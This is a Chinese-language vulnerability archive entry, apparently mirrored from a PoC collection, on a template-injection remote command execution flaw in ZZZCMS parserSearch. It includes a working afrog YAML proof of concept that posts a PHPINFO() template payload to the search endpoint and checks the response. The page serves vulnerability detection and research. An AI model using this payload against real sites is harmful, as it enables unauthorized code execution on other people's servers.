---
title: 'zzzcms-parser-search-rce: ZZZCMS parserSearch 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: zzzcms-parser-search-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zzzcms-parser-search-rce.yaml
biupoc_url: https://poc.biu.life/ti/NFf6vuhQG9XB733Jgmt_zYT77VY3EE4y0Lfe_7Q5JYRVIgctdHyhStk9D0S4Q1-ARdn1_QsUCUzS_FF74H5XmCTj6A14a-WwZF6zKvoCbxzH9EvgklBtlWQ
references:
- https://peiqi.wgpsec.org/wiki/cms/ZZZCMS/ZZZCMS%20parserSearch%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1572262.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/zzzcms-v1.7.5-%E5%89%8D%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/ZZZCMS/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2021-32605
- https://github.com/tzwlhack/Vulnerability/blob/main/zzzcms%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%EF%BC%88CVE-2021-32605%EF%BC%89.md
- https://github.com/metaStor/Vuls/blob/main/zzzcms/zzzphp%20V2.1.0%20RCE/zzzphp%20V2.1.0%20RCE.md
---

# zzzcms-parser-search-rce: ZZZCMS parserSearch 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NFf6vuhQG9XB733Jgmt_zYT77VY3EE4y0Lfe_7Q5JYRVIgctdHyhStk9D0S4Q1-ARdn1_QsUCUzS_FF74H5XmCTj6A14a-WwZF6zKvoCbxzH9EvgklBtlWQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zzzcms-parser-search-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZZZCMS parserSearch 存在模板注入导致远程命令执行漏洞 app="zzzcms"

## PoC

```yaml
id: zzzcms-parser-search-rce

info:
  name: ZZZCMS parserSearch 远程命令执行漏洞
  author: daffainfo
  severity: critical
  description: ZZZCMS parserSearch 存在模板注入导致远程命令执行漏洞 app="zzzcms"
  reference:
    - http://wiki.peiqi.tech/wiki/cms/ZZZCMS/ZZZCMS%20parserSearch%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /?location=search
      headers:
        Pragma: no-cache
        Cache-Control: no-cache
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36
        Content-Type: text/plain
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
      body: |
        keys={if:=PHPINFO()}{end if}
    expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_zzzcms-parser-search-rce-zzzcms-parsersearch-远程命令执行漏洞.yaml`](../../pocs/2025/2025_zzzcms-parser-search-rce-zzzcms-parsersearch-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zzzcms-parser-search-rce.yaml
- https://peiqi.wgpsec.org/wiki/cms/ZZZCMS/ZZZCMS%20parserSearch%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1572262.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/zzzcms-v1.7.5-%E5%89%8D%E5%8F%B0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/ZZZCMS/README.md
- https://nvd.nist.gov/vuln/detail/CVE-2021-32605
- https://github.com/tzwlhack/Vulnerability/blob/main/zzzcms%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%EF%BC%88CVE-2021-32605%EF%BC%89.md
- https://github.com/metaStor/Vuls/blob/main/zzzcms/zzzphp%20V2.1.0%20RCE/zzzphp%20V2.1.0%20RCE.md
